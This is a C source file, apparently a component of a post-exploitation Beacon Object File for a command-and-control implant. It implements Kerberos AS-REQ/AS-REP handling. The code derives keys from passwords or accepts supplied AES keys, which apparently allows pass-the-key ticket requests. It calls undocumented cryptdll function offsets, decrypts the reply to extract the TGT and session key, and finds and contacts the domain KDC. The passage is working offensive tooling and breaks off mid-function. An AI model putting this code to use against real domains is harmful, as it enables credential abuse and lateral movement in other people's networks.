//dgb_krb_flow.c - kerberos as-req/as-rep flow for bof


#include "beacon.h"
#include "dgb_krb_flow.h"
#include "dgb_api.h"
#include "dgb_krb5asn1.h"
#include "dgb_crypto.h"


//nonzero = build the old minimal tool-shaped AS-REQ ('legacyasreq' keyword)
int g_dgbLegacyAsreq = 0;

//explicit KDC override (kdc:<host> keyword); empty when unset
wchar_t g_dgbKdcOverride[260] = { 0 };

//KDC endpoint line is printed once per run, not per AS-REQ (redundant
//across identities in all-mode)
int g_dgbKdcLinePrinted = 0;


//ber/der parsing helpers

static BOOL ber_read_len(const uint8_t* buf, uint32_t cb, uint32_t* pOff, uint32_t* pLen)
{
    uint32_t off = *pOff;
    if (off >= cb) return FALSE;

    uint8_t b = buf[off++];
    if ((b & 0x80) == 0) {
        *pLen = b;
        *pOff = off;
        return (*pLen <= cb - off);
    }

    uint8_t n = b & 0x7F;
    if (n == 0 || n > 4 || off + n > cb) return FALSE;

    uint32_t v = 0;
    for (uint8_t i = 0; i < n; ++i) {
        v = (v << 8) | buf[off++];
    }
    *pLen = v;
    *pOff = off;
    return (*pLen <= cb - off);
}

static BOOL ber_peek_tlv(const uint8_t* buf, uint32_t cb, uint32_t off,
                         uint8_t* pTag, uint32_t* pHdrLen, uint32_t* pValLen)
{
    if (off >= cb) return FALSE;
    *pTag = buf[off++];

    uint32_t lenStart = off;
    uint32_t len = 0;
    if (!ber_read_len(buf, cb, &off, &len)) return FALSE;

    *pHdrLen = (off - lenStart) + 1;  // includes tag
    *pValLen = len;
    return (len <= cb - off);
}


//string helpers

static void towupper_inplace(wchar_t* s)
{
    while (*s) {
        if (*s >= L'a' && *s <= L'z') *s -= 32;
        s++;
    }
}

static void towlower_inplace(wchar_t* s)
{
    while (*s) {
        if (*s >= L'A' && *s <= L'Z') *s += 32;
        s++;
    }
}

static uint32_t wcslen_safe(const wchar_t* s)
{
    uint32_t len = 0;
    while (s && *s) { len++; s++; }
    return len;
}

static void wcscpy_safe(wchar_t* dst, uint32_t dstCap, const wchar_t* src)
{
    if (!dst || dstCap == 0) return;
    uint32_t i = 0;
    while (src && src[i] && i < dstCap - 1) {
        dst[i] = src[i];
        i++;
    }
    dst[i] = L'\0';
}

static void wcscat_safe(wchar_t* dst, uint32_t dstCap, const wchar_t* src)
{
    uint32_t dstLen = wcslen_safe(dst);
    if (dstLen >= dstCap - 1) return;
    wcscpy_safe(dst + dstLen, dstCap - dstLen, src);
}

//convert wide string to ascii (for kerberos names)
static uint32_t wcs_to_ascii(const wchar_t* w, char* out, uint32_t outCap)
{
    uint32_t i = 0;
    while (w && *w && i < outCap - 1) {
        out[i++] = (char)(*w < 128 ? *w : '?');
        w++;
    }
    out[i] = '\0';
    return i;
}


//build salt string

uint32_t DgbKrbBuildSalt(
    const wchar_t* realm,
    const wchar_t* username,
    wchar_t* saltOut,
    uint32_t saltOutCap)
{
    if (!saltOut || saltOutCap < 2) return 0;
    saltOut[0] = L'\0';

    uint32_t userLen = wcslen_safe(username);
    BOOL isMachine = (userLen > 0 && username[userLen - 1] == L'$');

    //copy and uppercase realm
    wchar_t realmUp[256] = {0};
    wcscpy_safe(realmUp, 256, realm);
    towupper_inplace(realmUp);

    if (isMachine) {
        //machine account: REALM + "host" + hostname.lower + "." + realm.lower
        wchar_t host[128] = {0};
        for (uint32_t i = 0; i < userLen - 1 && i < 126; i++) {
            host[i] = username[i];
        }
        towlower_inplace(host);

        wchar_t realmLow[256] = {0};
        wcscpy_safe(realmLow, 256, realm);
        towlower_inplace(realmLow);

        wcscpy_safe(saltOut, saltOutCap, realmUp);
        wcscat_safe(saltOut, saltOutCap, L"host");
        wcscat_safe(saltOut, saltOutCap, host);
        wcscat_safe(saltOut, saltOutCap, L".");
        wcscat_safe(saltOut, saltOutCap, realmLow);
    } else {
        //user account: REALM + username.lower
        wchar_t userLow[128] = {0};
        wcscpy_safe(userLow, 128, username);
        towlower_inplace(userLow);

        wcscpy_safe(saltOut, saltOutCap, realmUp);
        wcscat_safe(saltOut, saltOutCap, userLow);
    }

    return wcslen_safe(saltOut);
}


//password-to-key derivation

BOOL DgbKrbHashPassword(
    int etype,
    const wchar_t* password,
    const wchar_t* salt,
    int iterations,
    DGB_BUFFER* keyOut)
{
    DgbBufClear(keyOut);

    //get encryption system
    KERB_ECRYPT* pCs = NULL;
    NTSTATUS st = DgbCDLocateCSystem(etype, &pCs);
    if (st < 0 || !pCs) {
        DGB_DBG("[DGB] hash-password: CDLocateCSystem returned 0x%08X", st);
        return FALSE;
    }

    DGB_DBG("[DGB] hash-password: crypt-system=%p key-size=%d", pCs, pCs->KeySize);

    //hashPassword function pointer
    //windows KERB_ECRYPT layout on x64 (from cryptdll):
    //   0: Type (4), BlockSize(4), Reserved1(4), KeySize(4)     = 16 bytes
    //  16: MetaSize(4), Reserved2(4), Reserved3(4), Reserved4(4) = 16 bytes
    //  32: AlgorithmName (8)                                     = 8 bytes
    //  40: Initialize (8)
    //  48: Encrypt (8)
    //  56: Decrypt (8)
    //  64: Finish (8)
    //  72: HashPassword (8) <-- this is what we need
    //
    //hashPassword is at byte offset 72 = 9 void* slots from start
    typedef LONG (WINAPI *PFN_HashPassword)(
        UNICODE_STRING* Password,
        UNICODE_STRING* Salt,
        int IterationCount,
        uint8_t* Output);

    //access HashPassword at byte offset 72
    uint8_t* base = (uint8_t*)pCs;
    PFN_HashPassword fnHash = *(PFN_HashPassword*)(base + 72);

    DGB_DBG("[DGB] hash-password: hash-fn=%p", fnHash);

    if (!fnHash) {
        DGB_DBG("[DGB] hash-password: hash-fn is NULL");
        return FALSE;
    }

    //build UNICODE_STRING for password
    UNICODE_STRING pwdStr = {0};
    pwdStr.Buffer = (PWSTR)password;
    pwdStr.Length = (USHORT)(wcslen_safe(password) * sizeof(wchar_t));
    pwdStr.MaximumLength = pwdStr.Length;

    //build UNICODE_STRING for salt
    UNICODE_STRING saltStr = {0};
    saltStr.Buffer = (PWSTR)salt;
    saltStr.Length = (USHORT)(wcslen_safe(salt) * sizeof(wchar_t));
    saltStr.MaximumLength = saltStr.Length;

    //get key size from structure at byte offset 12 (KeySize field).
    //defensive: these vtable byte offsets are a hardcoded contract with
    //cryptdll's internal KERB_ECRYPT layout - validate before calling into
    //it so a future layout shift fails cleanly instead of jumping into
    //garbage
    uint32_t keySize = *(uint32_t*)(base + 12);
    if (keySize != 16 && keySize != 32) {
        DGB_ERR("[DGB] hash-password: KERB_ECRYPT key-size %u looks wrong (struct layout drift?)", keySize);
        return FALSE;
    }
    if ((uintptr_t)fnHash < 0x10000) {
        DGB_ERR("[DGB] hash-password: HashPassword pointer %p looks wrong", (void*)fnHash);
        return FALSE;
    }
    DGB_DBG("[DGB] hash-password: key-size=%d iterations=%d", keySize, iterations);

    DgbBufInit(keyOut, keySize);
    DgbBufResize(keyOut, keySize);

    //hash the password
    st = fnHash(&pwdStr, &saltStr, iterations, keyOut->data);
    DGB_DBG("[DGB] hash-password: hash-fn => 0x%08X", st);

    if (st < 0) {
        DgbBufClear(keyOut);
        return FALSE;
    }

    return TRUE;
}


//kerberos encryption

BOOL DgbKrbEncrypt(
    int etype,
    KERB_KEY_USAGE keyUsage,
    const DGB_BUFFER* key,
    const DGB_BUFFER* plain,
    DGB_BUFFER* cipher)
{
    DgbBufClear(cipher);

    //rc4-hmac: native rfc 4757 path (see DgbKrbDecrypt)
    if (etype == 23) {
        return DgbRc4HmacEncrypt(keyUsage, key, plain, cipher);
    }

    KERB_ECRYPT* pCs = NULL;
    NTSTATUS st = DgbCDLocateCSystem(etype, &pCs);
    if (st < 0 || !pCs) return FALSE;

    //get key size from structure at byte offset 12
    uint8_t* base = (uint8_t*)pCs;
    uint32_t keySize = *(uint32_t*)(base + 12);
    if ((int)key->length != (int)keySize) return FALSE;

    //function pointers at correct byte offsets:
    //  40: Initialize
    //  48: Encrypt
    //  56: Decrypt
    //  64: Finish
    typedef LONG (WINAPI *PFN_Initialize)(const uint8_t* Key, int KeySize, uint32_t KeyUsage, void** Context);
    typedef LONG (WINAPI *PFN_Encrypt)(void* Context, uint8_t* Input, int InputSize, uint8_t* Output, int* OutputSize);
    typedef LONG (WINAPI *PFN_Finish)(void** Context);

    PFN_Initialize fnInit = *(PFN_Initialize*)(base + 40);
    PFN_Encrypt fnEncrypt = *(PFN_Encrypt*)(base + 48);
    PFN_Finish fnFinish = *(PFN_Finish*)(base + 64);

    if (!fnInit || !fnEncrypt || !fnFinish) return FALSE;

    void* ctx = NULL;
    st = fnInit(key->data, key->length, (uint32_t)keyUsage, &ctx);
    if (st < 0 || !ctx) return FALSE;

    //output size = input + metadata (HeaderSize is at offset 16)
    uint32_t headerSize = *(uint32_t*)(base + 16);
    int outSize = (int)plain->length + (int)headerSize + 32;  //conservative estimate
    DgbBufInit(cipher, outSize);
    DgbBufResize(cipher, outSize);

    st = fnEncrypt(ctx, plain->data, (int)plain->length, cipher->data, &outSize);
    fnFinish(&ctx);

    if (st < 0 || outSize <= 0) {
        DgbBufClear(cipher);
        return FALSE;
    }

    cipher->length = (uint32_t)outSize;
    return TRUE;
}


//kerberos decryption

BOOL DgbKrbDecrypt(
    int etype,
    KERB_KEY_USAGE keyUsage,
    const DGB_BUFFER* key,
    const DGB_BUFFER* cipher,
    DGB_BUFFER* plain)
{
    DgbBufClear(plain);

    //rc4-hmac: native rfc 4757 path - the cryptdll rc4 engine's decrypt
    //fails on rc4-deprecated builds (Server 2025 era), so etype 23 never
    //touches it
    if (etype == 23) {
        return DgbRc4HmacDecrypt(keyUsage, key, cipher, plain);
    }

    DGB_DBG("[DGB] krb-decrypt: etype=%d usage=%d key-len=%d cipher-len=%d",
        etype, (int)keyUsage, key->length, cipher->length);

    KERB_ECRYPT* pCs = NULL;
    NTSTATUS st = DgbCDLocateCSystem(etype, &pCs);
    if (st < 0 || !pCs) {
        DGB_DBG("[DGB] krb-decrypt: CDLocateCSystem => 0x%08X (pCs=%p)", st, pCs);
        return FALSE;
    }

    //get key size from structure at byte offset 12
    uint8_t* base = (uint8_t*)pCs;
    uint32_t keySize = *(uint32_t*)(base + 12);
    DGB_DBG("[DGB] krb-decrypt: key size expected=%d actual=%d", keySize, key->length);
    if ((int)key->length != (int)keySize) {
        DGB_DBG("[DGB] krb-decrypt: key size does not match");
        return FALSE;
    }

    //function pointers at correct byte offsets:
    //  40: Initialize
    //  48: Encrypt
    //  56: Decrypt
    //  64: Finish
    typedef LONG (WINAPI *PFN_Initialize)(const uint8_t* Key, int KeySize, uint32_t KeyUsage, void** Context);
    typedef LONG (WINAPI *PFN_Decrypt)(void* Context, uint8_t* Input, int InputSize, uint8_t* Output, int* OutputSize);
    typedef LONG (WINAPI *PFN_Finish)(void** Context);

    PFN_Initialize fnInit = *(PFN_Initialize*)(base + 40);
    PFN_Decrypt fnDecrypt = *(PFN_Decrypt*)(base + 56);
    PFN_Finish fnFinish = *(PFN_Finish*)(base + 64);

    if (!fnInit || !fnDecrypt || !fnFinish) {
        DGB_DBG("[DGB] krb-decrypt: NULL function pointers (init=%p decrypt=%p finish=%p)", fnInit, fnDecrypt, fnFinish);
        return FALSE;
    }

    void* ctx = NULL;
    st = fnInit(key->data, key->length, (uint32_t)keyUsage, &ctx);
    if (st < 0 || !ctx) {
        DGB_DBG("[DGB] krb-decrypt: fnInit => 0x%08X (ctx=%p)", st, ctx);
        return FALSE;
    }

    //output size = input + metadata space
    int outSize = (int)cipher->length + 64;
    DgbBufInit(plain, outSize);
    DgbBufResize(plain, outSize);

    st = fnDecrypt(ctx, cipher->data, (int)cipher->length, plain->data, &outSize);
    fnFinish(&ctx);

    if (st < 0 || outSize <= 0) {
        DGB_DBG("[DGB] krb-decrypt: fnDecrypt => 0x%08X (out-size=%d)", st, outSize);
        DgbBufClear(plain);
        return FALSE;
    }

    DGB_DBG("[DGB] krb-decrypt: ok, out-len=%d", outSize);
    plain->length = (uint32_t)outSize;
    return TRUE;
}


//parse as-rep: extract ticket and enc-part

BOOL DgbKrbPeelAsRep(
    const DGB_BUFFER* asrepDer,
    DGB_BUFFER* ticketDer,
    int* encEtype,
    DGB_BUFFER* encCipher)
{
    DgbBufClear(ticketDer);
    DgbBufClear(encCipher);
    *encEtype = 0;

    if (!asrepDer || asrepDer->length < 10) return FALSE;
    if (asrepDer->data[0] != 0x6B) return FALSE;  //aS-REP Application tag

    const uint8_t* b = asrepDer->data;
    uint32_t n = asrepDer->length;

    //skip outer APPLICATION tag
    uint8_t tApp; uint32_t hApp, vApp;
    if (!ber_peek_tlv(b, n, 0, &tApp, &hApp, &vApp) || tApp != 0x6B) return FALSE;

    //inner SEQUENCE
    uint32_t inner = hApp;
    uint8_t tSeq; uint32_t hSeq, vSeq;
    if (!ber_peek_tlv(b, n, inner, &tSeq, &hSeq, &vSeq) || tSeq != 0x30) return FALSE;

    uint32_t cur = inner + hSeq;
    uint32_t end = cur + vSeq;

    BOOL gotTicket = FALSE;
    BOOL gotEnc = FALSE;

    while (cur < end) {
        uint8_t ct; uint32_t ch, cv;
        if (!ber_peek_tlv(b, n, cur, &ct, &ch, &cv)) break;

        if (ct == 0xA5) {  // ticket [5]
            uint32_t tkInner = cur + ch;
            uint8_t tTk; uint32_t hTk, vTk;
            if (ber_peek_tlv(b, n, tkInner, &tTk, &hTk, &vTk)) {
                DgbBufInit(ticketDer, hTk + vTk);
                DgbBufAppend(ticketDer, b + tkInner, hTk + vTk);
                gotTicket = TRUE;
            }
        }
        else if (ct == 0xA6) {  // enc-part [6] EncryptedData
            uint32_t edInner = cur + ch;
            uint8_t tED; uint32_t hED, vED;
            if (!ber_peek_tlv(b, n, edInner, &tED, &hED, &vED) || tED != 0x30) {
                cur += ch + cv;
                continue;
            }

            uint32_t ec = edInner + hED;
            uint32_t ee = ec + vED;

            while (ec < ee) {
                uint8_t et; uint32_t eh, ev;
                if (!ber_peek_tlv(b, n, ec, &et, &eh, &ev)) break;

                if (et == 0xA0) {  // etype [0]
                    uint8_t tInt; uint32_t hInt, vInt;
                    if (ber_peek_tlv(b, n, ec + eh, &tInt, &hInt, &vInt) &&
                        tInt == 0x02 && vInt > 0 && vInt <= 4)
                    {
                        int v = 0;
                        uint32_t p = ec + eh + hInt;
                        for (uint32_t i = 0; i < vInt; ++i) v = (v << 8) | b[p + i];
                        *encEtype = v;
                    }
                }
                else if (et == 0xA2) {  // cipher [2]
                    uint8_t t04; uint32_t h04, v04;
                    if (ber_peek_tlv(b, n, ec + eh, &t04, &h04, &v04) && t04 == 0x04) {
                        DgbBufInit(encCipher, v04);
                        DgbBufAppend(encCipher, b + ec + eh + h04, v04);
                    }
                }

                ec += eh + ev;
            }

            gotEnc = (*encEtype != 0 && encCipher->length > 0);
        }

        cur += ch + cv;
    }

    return gotTicket && gotEnc;
}


//extract session key from encasreppart

BOOL DgbKrbExtractSessionKey(
    const DGB_BUFFER* encPartPlain,
    int* sessEtype,
    DGB_BUFFER* sessKey)
{
    *sessEtype = 0;
    DgbBufClear(sessKey);

    if (!encPartPlain || encPartPlain->length < 10) return FALSE;

    const uint8_t* pb = encPartPlain->data;
    uint32_t pn = encPartPlain->length;

    //encASRepPart ::= [APPLICATION 25] SEQUENCE
    uint8_t t79; uint32_t h79, v79;
    if (!ber_peek_tlv(pb, pn, 0, &t79, &h79, &v79) || t79 != 0x79) return FALSE;

    uint32_t appInner = h79;
    uint8_t t30; uint32_t h30, v30;
    if (!ber_peek_tlv(pb, pn, appInner, &t30, &h30, &v30) || t30 != 0x30) return FALSE;

    uint32_t cur = appInner + h30;
    uint32_t end = cur + v30;

    while (cur < end) {
        uint8_t ct; uint32_t ch, cv;
        if (!ber_peek_tlv(pb, pn, cur, &ct, &ch, &cv)) break;

        if (ct == 0xA0) {  // key [0]
            uint32_t keyInner = cur + ch;
            uint8_t ktSeq; uint32_t khSeq, kvSeq;
            if (!ber_peek_tlv(pb, pn, keyInner, &ktSeq, &khSeq, &kvSeq) || ktSeq != 0x30) {
                cur += ch + cv;
                continue;
            }

            uint32_t kc = keyInner + khSeq;
            uint32_t ke = kc + kvSeq;

            while (kc < ke) {
                uint8_t kt; uint32_t kh, kv;
                if (!ber_peek_tlv(pb, pn, kc, &kt, &kh, &kv)) break;

                if (kt == 0xA0) {  // keytype
                    uint8_t tInt; uint32_t hInt, vInt;
                    if (ber_peek_tlv(pb, pn, kc + kh, &tInt, &hInt, &vInt) &&
                        tInt == 0x02 && vInt > 0 && vInt <= 4)
                    {
                        int v = 0;
                        uint32_t p = kc + kh + hInt;
                        for (uint32_t i = 0; i < vInt; ++i) v = (v << 8) | pb[p + i];
                        *sessEtype = v;
                    }
                }
                else if (kt == 0xA1) {  // keyvalue
                    uint8_t t04; uint32_t h04, v04;
                    if (ber_peek_tlv(pb, pn, kc + kh, &t04, &h04, &v04) && t04 == 0x04) {
                        DgbBufInit(sessKey, v04);
                        DgbBufAppend(sessKey, pb + kc + kh + h04, v04);
                    }
                }

                kc += kh + kv;
            }
        }

        cur += ch + cv;
    }

    return (*sessEtype != 0 && sessKey->length > 0);
}


//process as-rep

BOOL DgbKrbProcessAsRep(
    const DGB_BUFFER* asrepDer,
    const wchar_t* password,
    const wchar_t* salt,
    AS_REP_OUTPUT* output)
{
    MSVCRT$memset(output, 0, sizeof(AS_REP_OUTPUT));

    //1 Extract ticket and enc-part
    DGB_BUFFER ticketDer = {0};
    DGB_BUFFER encCipher = {0};
    int encEtype = 0;

    if (!DgbKrbPeelAsRep(asrepDer, &ticketDer, &encEtype, &encCipher)) {
        return FALSE;
    }
    DGB_DBG("[DGB] as-rep: enc-part etype=%d", encEtype);

    //2 Long-term key. key mode: use the supplied key material when the
    //enc-part etype matches it (we offered only that etype, so a mismatch
    //means the KDC refused it)
    int iters = (encEtype == 17 || encEtype == 18) ? 4096 : 0;

    DGB_BUFFER ltk = {0};
    if (g_dgbKeyMode != DGB_KEYMODE_NONE) {
        int modeEtype = (g_dgbKeyMode == DGB_KEYMODE_AES128) ? 17 : 18;
        if (encEtype != modeEtype) {
            DGB_ERR(
                "[DGB] as-rep: enc-part etype %d differs from the supplied key's etype %d "
                "(the KDC would not issue the offered etype)",
                encEtype, modeEtype);
            DgbBufFree(&ticketDer);
            DgbBufFree(&encCipher);
            return FALSE;
        }
        DgbBufInit(&ltk, g_dgbKeyLen);
        DgbBufAppend(&ltk, g_dgbKeyBytes, g_dgbKeyLen);
        if (ltk.length != g_dgbKeyLen) {
            DGB_ERR( "[DGB] as-rep: could not allocate the key-mode key buffer");
            DgbBufFree(&ticketDer);
            DgbBufFree(&encCipher);
            return FALSE;
        }
    } else if (!DgbKrbHashPassword(encEtype, password, salt, iters, &ltk)) {
        DGB_ERR(
            "[DGB] as-rep: no key derivation for enc-part etype=%d (cryptdll lacks it?)", encEtype);
        DgbBufFree(&ticketDer);
        DgbBufFree(&encCipher);
        return FALSE;
    }

    //3 Decrypt enc-part (keyUsage 3 = AsRepEncryptedPart)
    DGB_BUFFER plain = {0};
    if (!DgbKrbDecrypt(encEtype, KU_AsRepEncryptedPart, &ltk, &encCipher, &plain)) {
        DgbBufFree(&ticketDer);
        DgbBufFree(&encCipher);
        DgbBufFree(&ltk);
        return FALSE;
    }

    DgbBufFree(&encCipher);
    DgbBufFree(&ltk);

    //4 Extract session key
    int sessEtype = 0;
    DGB_BUFFER sessKey = {0};
    if (!DgbKrbExtractSessionKey(&plain, &sessEtype, &sessKey)) {
        DgbBufFree(&ticketDer);
        DgbBufFree(&plain);
        return FALSE;
    }

    //6 Fill output
    output->sessionEtype = sessEtype;
    DgbBufCopy(&output->sessionKey, &sessKey);
    DgbBufCopy(&output->ticketDer, &ticketDer);
    DgbBufCopy(&output->encPartPlain, &plain);

    DgbBufFree(&ticketDer);
    DgbBufFree(&plain);
    DgbBufFree(&sessKey);

    return TRUE;
}


//cleanup functions

void DgbKrbFreeAsReqResult(AS_REQ_RESULT* result)
{
    if (!result) return;
    DgbBufFree(&result->rawRepDer);
    MSVCRT$memset(result, 0, sizeof(AS_REQ_RESULT));
}

void DgbKrbFreeAsRepOutput(AS_REP_OUTPUT* output)
{
    if (!output) return;
    DgbBufFree(&output->sessionKey);
    DgbBufFree(&output->ticketDer);
    DgbBufFree(&output->encPartPlain);
    MSVCRT$memset(output, 0, sizeof(AS_REP_OUTPUT));
}


//get current system time as kerb_time

static void get_current_kerb_time(ASN1generalizedtime_t* kt)
{
    SYSTEMTIME st = {0};
    g_api.pGetSystemTime(&st);
    kt->year = (uint16_t)st.wYear;
    kt->month = (uint8_t)st.wMonth;
    kt->day = (uint8_t)st.wDay;
    kt->hour = (uint8_t)st.wHour;
    kt->minute = (uint8_t)st.wMinute;
    kt->second = (uint8_t)st.wSecond;
}


//add hours to kerb_time (handles month/year rollover via FILETIME)

static void add_hours_to_time(ASN1generalizedtime_t* kt, int hours)
{
    if (!g_api.pSystemTimeToFileTime || !g_api.pFileTimeToSystemTime) {
        //fallback: hour add without rollover handling
        int totalHours = kt->hour + hours;
        int extraDays = totalHours / 24;
        kt->hour = (uint8_t)(totalHours % 24);
        kt->day += (uint8_t)extraDays;
        return;
    }

    SYSTEMTIME st;
    MSVCRT$memset(&st, 0, sizeof(st));
    st.wYear = kt->year;
    st.wMonth = kt->month;
    st.wDay = kt->day;
    st.wHour = kt->hour;
    st.wMinute = kt->minute;
    st.wSecond = kt->second;

    FILETIME ft;
    if (!g_api.pSystemTimeToFileTime(&st, &ft)) return;

    //add hours as 64-bit 100ns ticks
    ULONGLONG ticks = ((ULONGLONG)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
    ticks += (ULONGLONG)(LONGLONG)hours * 3600ULL * 10000000ULL;
    ft.dwLowDateTime = (DWORD)(ticks & 0xFFFFFFFFULL);
    ft.dwHighDateTime = (DWORD)(ticks >> 32);

    SYSTEMTIME st2;
    MSVCRT$memset(&st2, 0, sizeof(st2));
    if (!g_api.pFileTimeToSystemTime(&ft, &st2)) return;

    kt->year = (uint16_t)st2.wYear;
    kt->month = (uint8_t)st2.wMonth;
    kt->day = (uint8_t)st2.wDay;
    kt->hour = (uint8_t)st2.wHour;
    kt->minute = (uint8_t)st2.wMinute;
    kt->second = (uint8_t)st2.wSecond;
}


//resolve kdc hostname to ip

static BOOL resolve_kdc(const wchar_t* host, uint32_t* outIp)
{
    if (!host || !*host) return FALSE;
    if (!g_api.pGethostbyname) {
        DGB_DBG("[DGB] kdc: gethostbyname unavailable");
        return FALSE;
    }

    //convert wide string to ASCII
    char hostA[260] = {0};
    wcs_to_ascii(host, hostA, sizeof(hostA));
    DGB_DBG("[DGB] kdc: DNS lookup for '%s'", hostA);

    struct hostent* he = g_api.pGethostbyname(hostA);
    if (!he || !he->h_addr_list || !he->h_addr_list[0]) {
        DGB_DBG("[DGB] kdc: gethostbyname unsuccessful (he=%p)", he);
        return FALSE;
    }

    //get IPv4 address
    *outIp = *(uint32_t*)he->h_addr_list[0];
    return TRUE;
}


//get kdc host: explicit override first, then DsGetDcName on the target
//domain (works in SYSTEM/service contexts where LOGONSERVER is absent),
//then the LOGONSERVER environment variable as final fallback

static BOOL get_kdc_host(const wchar_t* domain, const wchar_t* kdcOverride,
                         wchar_t* hostOut, uint32_t hostCap, const char** sourceOut)
{
    *sourceOut = "dc: override";

    if (kdcOverride && *kdcOverride) {
        wcscpy_safe(hostOut, hostCap, kdcOverride);
        return TRUE;
    }

    //DsGetDcName (already resolved for addcomputer) - works for SYSTEM and
    //service tokens that have no LOGONSERVER environment
    if (domain && *domain && g_api.pDsGetDcName && g_api.pNetApiBufferFree) {
        PDOMAIN_CONTROLLER_INFOW info = NULL;
        DWORD rc = g_api.pDsGetDcName(NULL, domain, NULL, NULL,
            DS_DIRECTORY_SERVICE_REQUIRED | DS_RETURN_DNS_NAME, &info);
        if (rc == 0 && info) {
            const wchar_t* p = info->DomainControllerName;
            while (*p == L'\\' || *p == L'/') p++;  //strip leading backslashes
            wcscpy_safe(hostOut, hostCap, p);
            g_api.pNetApiBufferFree(info);
            *sourceOut = "DC locator";
            return TRUE;
        }
        DGB_DBG("[DGB] kdc: DsGetDcNameW(%ls) returned err=%u", domain, (unsigned)rc);
    }

    //get from LOGONSERVER environment variable
    if (!g_api.pGetEnvironmentVariableW) {
        DGB_DBG("[DGB] kdc: GetEnvironmentVariableW unavailable");
        return FALSE;
    }

    DWORD n = g_api.pGetEnvironmentVariableW(L"LOGONSERVER", hostOut, hostCap);
    if (n > 0 && n < hostCap) {
        //strip leading backslashes
        wchar_t* p = hostOut;
        while (*p == L'\\' || *p == L'/') p++;
        if (p != hostOut) {
            MSVCRT$memmove(hostOut, p, (wcslen_safe(p) + 1) * sizeof(wchar_t));
        }
        *sourceOut = "LOGONSERVER env";
        return TRUE;
    }

    return FALSE;
}


//kdc network communication, udp

static BOOL kdc_send_udp(const DGB_BUFFER* request, uint32_t kdcIp, DGB_BUFFER* response)
{
    DgbBufClear(response);

    DGB_DBG("[DGB] udp: verifying socket APIs");
    if (!g_api.pSocket) { DGB_DBG("[DGB] udp: socket export is NULL"); return FALSE; }
    if (!g_api.pSend) { DGB_DBG("[DGB] udp: send export is NULL"); return FALSE; }
    if (!g_api.pRecv) { DGB_DBG("[DGB] udp: recv export is NULL"); return FALSE; }
    if (!g_api.pClosesocket) { DGB_DBG("[DGB] udp: closesocket export is NULL"); return FALSE; }
    if (!g_api.pConnect) { DGB_DBG("[DGB] udp: connect export is NULL"); return FALSE; }
    if (!g_api.pHtons) { DGB_DBG("[DGB] udp: htons export is NULL"); return FALSE; }

    DGB_DBG("[DGB] udp: creating socket");
    SOCKET s = g_api.pSocket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (s == INVALID_SOCKET) {
        DGB_DBG("[DGB] udp: socket creation unsuccessful");
        return FALSE;
    }
    DGB_DBG("[DGB] udp: socket handle %llu", (unsigned long long)s);

    //setup destination address
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = g_api.pHtons(88);  //kerberos port
    addr.sin_addr.s_addr = kdcIp;

    DGB_DBG("[DGB] udp: connecting");
    //connect (for UDP this just sets default destination)
    if (g_api.pConnect(s, (struct sockaddr*)&addr, sizeof(addr)) == SOCKET_ERROR) {
        DGB_DBG("[DGB] udp: connect unsuccessful");
        g_api.pClosesocket(s);
        return FALSE;
    }

    DGB_DBG("[DGB] udp: sending %d bytes", request->length);
    //send request
    int sent = g_api.pSend(s, (const char*)request->data, (int)request->length, 0);
    if (sent != (int)request->length) {
        DGB_DBG("[DGB] udp: send unsuccessful (sent=%d)", sent);
        g_api.pClosesocket(s);
        return FALSE;
    }

    //set receive timeout (3 seconds)
    if (g_api.pSetsockopt) {
        DWORD timeout = 3000;
        g_api.pSetsockopt(s, SOL_SOCKET, SO_RCVTIMEO, (const char*)&timeout, sizeof(timeout));
    }

    DGB_DBG("[DGB] udp: awaiting reply");
    //receive response - use heap allocation (stack is limited in BOF)
    //uDP Kerberos responses are typically small; if >4KB, KDC returns error 52
    uint32_t bufSize = 8192;
    uint8_t* buf = (uint8_t*)LocalAlloc(LMEM_FIXED, bufSize);
    if (!buf) {
        DGB_DBG("[DGB] udp: LocalAlloc returned NULL");
        g_api.pClosesocket(s);
        return FALSE;
    }

    int rd = g_api.pRecv(s, (char*)buf, (int)bufSize, 0);
    DGB_DBG("[DGB] udp: recv => %d", rd);
    g_api.pClosesocket(s);

    if (rd <= 0) {
        LocalFree(buf);
        return FALSE;
    }

    DgbBufInit(response, rd);
    DgbBufAppend(response, buf, rd);
    LocalFree(buf);
    return TRUE;
}


//kdc network communication - tcp

static BOOL kdc_send_tcp(const DGB_BUFFER* request, uint32_t kdcIp, DGB_BUFFER* response)
{
    DgbBufClear(response);
    if (!g_api.pSocket || !g_api.pSend || !g_api.pRecv || !g_api.pClosesocket) {
        return FALSE;
    }

    SOCKET s = g_api.pSocket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (s == INVALID_SOCKET) {
        return FALSE;
    }

    //setup destination address
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = g_api.pHtons(88);  //kerberos port
    addr.sin_addr.s_addr = kdcIp;

    //connect
    if (g_api.pConnect(s, (struct sockaddr*)&addr, sizeof(addr)) == SOCKET_ERROR) {
        g_api.pClosesocket(s);
        return FALSE;
    }

    //build framed request: 4-byte length (big-endian) + data
    uint8_t lenBuf[4];
    lenBuf[0] = (uint8_t)((request->length >> 24) & 0xFF);
    lenBuf[1] = (uint8_t)((request->length >> 16) & 0xFF);
    lenBuf[2] = (uint8_t)((request->length >> 8) & 0xFF);
    lenBuf[3] = (uint8_t)(request->length & 0xFF);

    //send length prefix
    if (g_api.pSend(s, (const char*)lenBuf, 4, 0) != 4) {
        g_api.pClosesocket(s);
        return FALSE;
    }

    //send request data
    int totalSent = 0;
    while (totalSent < (int)request->length) {
        int n = g_api.pSend(s, (const char*)request->data + totalSent,
                           (int)request->length - totalSent, 0);
        if (n <= 0) {
            g_api.pClosesocket(s);
            return FALSE;
        }
        totalSent += n;
    }

    //receive 4-byte length prefix
    uint8_t lhdr[4];
    int got = 0;
    while (got < 4) {
        int r = g_api.pRecv(s, (char*)lhdr + got, 4 - got, 0);
        if (r <= 0) {
            g_api.pClosesocket(s);
            return FALSE;
        }
        got += r;
    }

    uint32_t respLen = ((uint32_t)lhdr[0] << 24) | ((uint32_t)lhdr[1] << 16) |
                       ((uint32_t)lhdr[2] << 8) | (uint32_t)lhdr[3];

    if (respLen == 0 || respLen > 32 * 1024 * 1024) {
        g_api.pClosesocket(s);
        return FALSE;
    }

    //receive response body
    DgbBufInit(response, respLen);
    DgbBufResize(response, respLen);

    uint32_t rcv = 0;
    while (rcv < respLen) {
